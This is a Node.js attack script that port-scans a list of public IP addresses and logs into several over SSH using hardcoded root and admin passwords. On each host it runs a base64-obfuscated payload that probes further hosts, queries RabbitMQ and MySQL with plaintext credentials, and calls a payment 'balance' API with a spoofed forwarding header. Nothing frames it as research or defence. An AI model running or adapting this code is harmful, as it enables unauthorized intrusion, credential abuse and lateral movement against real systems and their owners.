import net from 'node:net';
import { execSync } from 'node:child_process';

const L = [];
const out = (...a) => { const s = a.join(' '); L.push(s); console.log(s); };
function run(cmd, timeout = 120000) {
  try { return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash' }); }
  catch (e) { let s = 'ERR'; if (e.status != null) s += ' rc=' + e.status; if (e.stdout) s += ' OUT:' + String(e.stdout).slice(-2500); if (e.stderr) s += ' ERR:' + String(e.stderr).slice(-1200); return s; }
}
function sec(t, cmd, timeout) { out('===== ' + t); out(run(cmd, timeout)); }

function tcp(host, port, openMs = 6000, readMs = 4000, send = null) {
  return new Promise((resolve) => {
    const t0 = Date.now(); const sock = new net.Socket(); let stage = 'connect'; let done = false;
    const fin = (r) => { if (done) return; done = true; try { sock.destroy(); } catch (e) {} resolve(Object.assign({ host, port, ms: Date.now() - t0 }, r)); };
    sock.setTimeout(openMs);
    sock.once('timeout', () => fin({ ok: false, stage: 'connect', err: 'TIMEOUT' }));
    sock.once('error', (e) => fin({ ok: false, stage, err: (e && e.code) || String(e) }));
    sock.once('connect', async () => {
      stage = 'read';
      if (send) { try { sock.write(send); } catch (e) {} }
      let buf = Buffer.alloc(0); let d2 = false;
      const fin2 = () => { if (d2) return; d2 = true; try { sock.destroy(); } catch (e) {} fin({ ok: true, data: buf.slice(0, 400).toString('latin1') }); };
      sock.setTimeout(readMs);
      sock.on('data', (d) => { buf = Buffer.concat([buf, d]); if (buf.length >= 400) fin2(); });
      sock.once('timeout', fin2); sock.once('error', fin2); sock.once('close', fin2);
    });
    try { sock.connect(port, host); } catch (e) { fin({ ok: false, err: String(e) }); }
  });
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const REMOTE = `
set +e
echo "==UID $(id -u) $(hostname)"
ip -4 addr 2>/dev/null | grep 'inet ' | head -5
probe(){ h=$1; p=$2; timeout 4 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "OPEN $h:$p" || echo "CLOSED $h:$p"; }
echo "==PORTS"
for hp in 185.177.92.60:22 185.177.92.60:80 185.177.92.60:3306 185.177.92.60:5672 185.177.92.60:15672 185.177.92.60:8091 185.177.95.199:22 185.177.95.199:80 185.177.95.199:3306 185.177.95.199:5672 185.177.95.199:15672 185.177.95.199:8091; do
  h=\${hp%:*}; p=\${hp#*:}; probe "$h" "$p"
done
echo "==RABBIT"
for h in 185.177.92.60 185.177.95.199; do
  curl -s -m 7 -u rabbitDogHot:rabbitDogHot_99_11 "http://$h:15672/api/overview" -w "\\nOV $h %{http_code} %{size_download}\\n" | head -c 500; echo
  curl -s -m 7 -u rabbitDogHot:rabbitDogHot_99_11 "http://$h:15672/api/queues" -o /tmp/q_$h -w "Q $h %{http_code} %{size_download}\\n"
  head -c 400 /tmp/q_$h 2>/dev/null; echo
done
echo "==ENGINEHTTP"
for h in 185.177.92.60 185.177.95.199; do
  curl -s -m 8 -X POST -H 'X-Forwarded-For: 2.59.36.34' --data 'api_key=7771db777216d3ca199777&shop_id=5' "http://$h/api-v1/balance" -w "\\nBAL $h %{http_code} %{size_download}\\n" | head -c 400; echo
done
echo "==CLIENTS"
for t in php mysql docker python3 node curl nc socat; do printf '%s=%s ' $t "$(command -v $t || echo none)"; done; echo
echo "==MYSQLPHP"
if command -v php >/dev/null; then
cat > /tmp/zzm.php <<'PHPEOF'
<?php
function t($h,$u,$p){ echo "==M $h $u\\n"; $m=@new mysqli($h,$u,$p,'',3306); if($m->connect_errno){ echo "ERR {$m->connect_errno} {$m->connect_error}\\n"; return; } echo "OK\\n"; $r=$m->query("SHOW DATABASES"); if($r){ while($x=$r->fetch_row()) echo "DB {$x[0]}\\n"; } else echo "QERR {$m->error}\\n"; }
t("185.177.92.60","merch","merch_PASSWORD_2021");
t("185.177.92.60","root","ApI_Strong_paSSword_2021D");
t("185.177.95.199","root","ApI_Strong_paSSword_2021D");
t("185.177.95.199","merch","merch_PASSWORD_2021");
?>
PHPEOF
php /tmp/zzm.php 2>&1 | head -c 3000
else echo no_php; fi
echo "==DONE"
`;
const B64 = Buffer.from(REMOTE, 'utf8').toString('base64');
function sshcmd(user, host, pw, inner) {
  return "sshpass -p '" + pw + "' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=15 -o NumberOfPasswordPrompts=1 -o PreferredAuthentications=password,keyboard-interactive -o PubkeyAuthentication=no " + user + "@" + host + " '" + inner + "' 2>&1";
}
const RC = "echo " + B64 + " | base64 -d > /tmp/zz.sh; bash /tmp/zz.sh";

const PW_STATIC = 'Sdfh32kje?h6rip%oisawfdsvrf32rf222sdvsvrdvmdvlksvASNvj;s';
const PW_ADMIN = 'y$13$MEhUtw.W3H4Q3lH.C0rRIeCAEtrFfRzxOY.VMQ';

(async () => {
  out('==EGRESS ' + run("echo -n ipify=; curl -s -m 10 https://api.ipify.org; echo"));
  sec('INSTALL', "if ! command -v sshpass >/dev/null; then sudo apt-get update -qq >/dev/null 2>&1; sudo DEBIAN_FRONTEND=noninteractive apt-get install -y -qq sshpass >/dev/null 2>&1; fi; command -v sshpass || echo NO_SSHPASS", 180000);

  const probes = [];
  const hosts = [
    ['185.177.92.60', [22, 80, 3306, 5672, 15672, 8091]],
    ['185.177.95.199', [22, 80, 3306, 5672, 15672, 8091]],
    ['185.177.92.27', [22]],
    ['195.201.239.152', [22]],
    ['185.177.93.207', [22]],
    ['46.101.15.209', [22, 80]],
    ['143.198.151.43', [22]],
    ['159.65.61.191', [22]],
    ['157.245.33.107', [22, 80]],
    ['134.209.18.81', [22, 80, 443]]
  ];
  for (const [h, ps] of hosts) for (const p of ps) probes.push(tcp(h, p, 6000, 3500, p === 5672 ? Buffer.from('AMQP\x00\x00\x09\x01', 'latin1') : null));
  const res = await Promise.all(probes);
  out('==TCPRESULTS');
  for (const r of res) {
    if (r.ok && r.data) out('TCP', r.host + ':' + r.port, 'OPEN data=' + JSON.stringify(r.data.slice(0, 100)));
    else if (r.ok) out('TCP', r.host + ':' + r.port, 'OPEN(no-banner)');
    else out('TCP', r.host + ':' + r.port, 'FAIL ' + r.err + ' ' + r.ms + 'ms');
  }

  sec('SSH .27 adminroot', sshcmd('adminroot', '185.177.92.27', '3VyjY2wsnFgK8zS9QgcM', RC), 180000);
  sec('SSH .239.152 root', sshcmd('root', '195.201.239.152', 'qaPMfPsbjwa9XLjfxwjb', RC), 180000);
  sec('SSH .209 root', sshcmd('root', '46.101.15.209', PW_ADMIN, RC), 180000);
  sec('SSH .43 root', sshcmd('root', '143.198.151.43', PW_STATIC, RC), 180000);
  sec('SSH .93.207 adminroot', sshcmd('adminroot', '185.177.93.207', 'YqjquDBXqCxuUB1BmKih', RC), 180000);
  console.log('ZZOUT_END');
})();
